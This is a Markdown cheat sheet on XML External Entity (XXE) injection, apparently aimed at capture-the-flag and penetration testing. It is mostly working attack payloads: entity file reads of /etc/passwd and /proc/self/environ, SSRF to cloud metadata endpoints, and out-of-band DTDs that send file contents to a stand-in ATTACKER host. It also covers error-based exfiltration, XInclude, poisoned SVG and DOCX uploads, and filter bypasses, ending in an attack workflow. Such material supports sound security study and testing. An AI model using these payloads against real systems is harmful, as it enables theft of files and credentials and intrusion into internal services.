# XXE

XML External Entity injection. Use when the server parses XML you control: request bodies, SOAP, SAML, SVG uploads, DOCX/XLSX/PPTX files, RSS/sitemap feeds, or XML config imports.

Modern libxml2 and hardened Java/.NET parsers disable external entities by default. Confirm entity expansion first, then test file reads and out-of-band paths.

## Detect

Inject an internal entity:

```xml
<?xml version="1.0"?>
<!DOCTYPE root [ <!ENTITY test "XXE_TEST"> ]>
<root>&test;</root>
```

If `XXE_TEST` is rendered in the response, entity substitution is enabled. Next check external file resolution:

```xml
<!DOCTYPE root [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<root>&xxe;</root>
```

When only one parameter is reflected, place the `DOCTYPE` before the existing root element or wrap the parameter in a valid XML document.

## Entry Points

- Request body with `Content-Type: application/xml` or `text/xml`.
- Endpoints that accept JSON but may also parse XML (try changing `Content-Type`).
- SVG uploads, office document import, PDF/XML conversion, RSS/sitemap fetchers.
- SOAP (`<soap:Envelope>`) and SAML (`<samlp:Response>`) parsed before authentication.

## File Read

```xml
<!DOCTYPE root [ <!ENTITY xxe SYSTEM "file:///flag.txt"> ]>
<root>&xxe;</root>
```

Common targets:

```text
/etc/passwd
/etc/hostname
/proc/self/environ
/proc/self/cmdline
/flag
/flag.txt
/var/www/html/index.php
/app/app.py
```

Windows paths use a `file://` URI:

```xml
<!DOCTYPE root [ <!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini"> ]>
<root>&xxe;</root>
```

PHP filters preserve source code, binary data, and newlines:

```xml
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/index.php">
]>
<root>&xxe;</root>
```

Decode the returned base64. If `expect` is installed (rare), try `expect://id` for direct command execution.

## SSRF

```xml
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "http://127.0.0.1:8080/admin">
]>
<root>&xxe;</root>
```

Use for internal admin panels and metadata endpoints that need no custom headers, such as AWS IMDSv1 (`http://169.254.169.254/latest/meta-data/`). If the response is not reflected, detect the request with an out-of-band listener.

## OOB

Use when direct file read is not reflected or the parser only reports errors.

Host `xxe.dtd` on the attacker server:

```xml
<!ENTITY % file SYSTEM "file:///flag.txt">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://ATTACKER/?x=%file;'>">
%eval;
%exfil;
```

Send the payload:

```xml
<!DOCTYPE root [
  <!ENTITY % dtd SYSTEM "http://ATTACKER/xxe.dtd">
  %dtd;
]>
<root/>
```

The external DTD is needed because parameter-entity references cannot be nested inside markup declarations in the internal subset.

If the file contains newlines or XML-breaking characters, exfiltrate it as base64:

```xml
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/flag.txt">
```

### Error-Based

Use when outbound HTTP is blocked or parser errors are visible. `error.dtd`:

```xml
<!ENTITY % file SYSTEM "file:///flag.txt">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

```xml
<!DOCTYPE root [
  <!ENTITY % dtd SYSTEM "http://ATTACKER/error.dtd">
  %dtd;
]>
<root/>
```

The parser error includes the file contents after `/nonexistent/`.

## XInclude

Use when `DOCTYPE` or entity declarations are blocked but XML parsing still works:

```xml
<root xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include href="file:///flag.txt" parse="text"/>
</root>
```

If you can only inject a single element, declare the namespace on the include itself:

```xml
<xi:include xmlns:xi="http://www.w3.org/2001/XInclude" href="file:///flag.txt" parse="text"/>
```

## File Formats

SVG upload:

```xml
<?xml version="1.0"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///flag.txt"> ]>
<svg xmlns="http://www.w3.org/2000/svg" width="200" height="50">
  <text x="10" y="30">&xxe;</text>
</svg>
```

DOCX/XLSX/PPTX: unzip the archive, insert the `DOCTYPE` and entity reference into the parsed XML part (`word/document.xml`, `xl/sharedStrings.xml`, etc.), then rezip and upload.

```bash
mkdir docx && cd docx
unzip ../input.docx
# edit word/document.xml
zip -r ../pwn.docx .
```

SOAP/SAML: prepend the `DOCTYPE` before the root element. If the document is signed, target unsigned parsing paths or endpoints that parse before signature verification.

## Bypasses

- Parser requires explicit external-entity support (for example PHP `LIBXML_NOENT`, or Java with secure processing disabled).
- WAF blocks `DOCTYPE`, `ENTITY`, or `SYSTEM`: try UTF-16 encoded XML with a BOM, parameter entities, XInclude, or an SVG/office upload.
- If only internal entities expand, look for a second sink (error messages, SSRF, template rendering).
- Try alternate path forms (`file:///flag` vs `file:/flag`) and wrapper variants if one scheme is filtered.

## Workflow

1. Find the XML sink and confirm internal entity expansion.
2. Try in-band file read (`file:///flag`, `/etc/passwd`, PHP filter for source).
3. If not reflected, test SSRF and OOB with an external DTD.
4. If `DOCTYPE` is filtered, switch to XInclude, SVG/office uploads, or encoding bypasses.
5. If direct read fails, use error-based or base64 exfiltration and pivot through internal services.

## References

- [PortSwigger XXE](https://portswigger.net/web-security/xxe)
- [PortSwigger Blind XXE](https://portswigger.net/web-security/xxe/blind)
- [OWASP XXE Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html)
- [HackTricks XXE](https://book.hacktricks.wiki/en/pentesting-web/xxe-xee-xml-external-entity.html)
- [PayloadsAllTheThings XXE](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection)
